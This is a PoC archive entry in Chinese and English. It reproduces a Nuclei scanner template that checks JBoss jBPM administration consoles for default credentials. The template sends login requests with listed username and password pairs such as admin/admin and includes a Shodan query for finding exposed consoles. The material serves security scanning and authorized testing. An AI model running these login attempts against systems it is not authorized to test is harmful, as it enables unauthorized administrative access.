---
title: 'jboss-jbpm-default-login: JBoss jBPM Administration Console Default Login - Detect'
cve: ''
severity: 高危
type: ''
vendor: redhat
product: jboss jbpm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jboss/jboss-jbpm-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hXCH9OJx-fVOulP-LtiwEJfHch1yKMrv5tOVdpqEeS6SI1jh6a1AhHVugsLl89KyYrqN3AVscLMUpsklY7ScaH7wi862O8LWIxUARC30ArC-2zTiI6yNs02uyNsoX3IoMw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/jboss/jboss-jbpm-admin.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jboss/jboss-jbpm-default-login.yaml
- https://s4e.io/tools/jboss-jbpm-default-login-scanner
- https://docs.jboss.org/jbpm/v5.1/userguide/ch11.html
- https://stackoverflow.com/questions/5415608/jboss-default-password
- https://docs.redhat.com/en/documentation/jboss_enterprise_application_platform_common_criteria_certification/5/epub/administration_console_quick_start_guide/
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
---

# jboss-jbpm-default-login: JBoss jBPM Administration Console Default Login - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hXCH9OJx-fVOulP-LtiwEJfHch1yKMrv5tOVdpqEeS6SI1jh6a1AhHVugsLl89KyYrqN3AVscLMUpsklY7ScaH7wi862O8LWIxUARC30ArC-2zTiI6yNs02uyNsoX3IoMw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jboss jbpm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JBoss jBPM Administration Console default login information was detected.

## PoC

```yaml
id: jboss-jbpm-default-login

info:
  name: JBoss jBPM Administration Console Default Login - Detect
  author: DhiyaneshDk
  severity: high
  description: JBoss jBPM Administration Console default login information was detected.
  reference:
    - https://github.com/PortSwigger/j2ee-scan/blob/master/src/main/java/burp/j2ee/issues/impl/JBossjBPMAdminConsole.java
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:redhat:jbpm:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 12
    shodan-query: html:"JBossWS"
    product: jbpm
    vendor: redhat
  tags: jboss,jbpm,default-login,vuln

http:
  - raw:
      - |
        GET /jbpm-console/app/tasks.jsf HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /jbpm-console/app/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{user}}&j_password={{pass}}
      - |
        GET /jbpm-console/app/tasks.jsf HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      user:
        - manager
        - user
        - shipper
        - admin
      pass:
        - manager
        - user
        - shipper
        - admin
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body_1
        words:
          - "JBoss jBPM Administration Console"

      - type: word
        part: body_3
        words:
          - "</span>Tasks"

      - type: status
        status:
          - 200
# digest: 490a00463044022034f378b171f97e927c048d5024db1fbe88138e2a24eb96e2dc43d9b6dca6ad7f02200b63cc77bb6c95e9d676cb38bb32c9e0cd28bbfce154d665d59c5741a1da03ee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jboss-jbpm-default-login-jboss-jbpm-administration-console-default-login-detect.yaml`](../../pocs/2025/2025_jboss-jbpm-default-login-jboss-jbpm-administration-console-default-login-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jboss/jboss-jbpm-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/jboss/jboss-jbpm-admin.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/jboss/jboss-jbpm-default-login.yaml
- https://s4e.io/tools/jboss-jbpm-default-login-scanner
- https://docs.jboss.org/jbpm/v5.1/userguide/ch11.html
- https://stackoverflow.com/questions/5415608/jboss-default-password
- https://docs.redhat.com/en/documentation/jboss_enterprise_application_platform_common_criteria_certification/5/epub/administration_console_quick_start_guide/
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
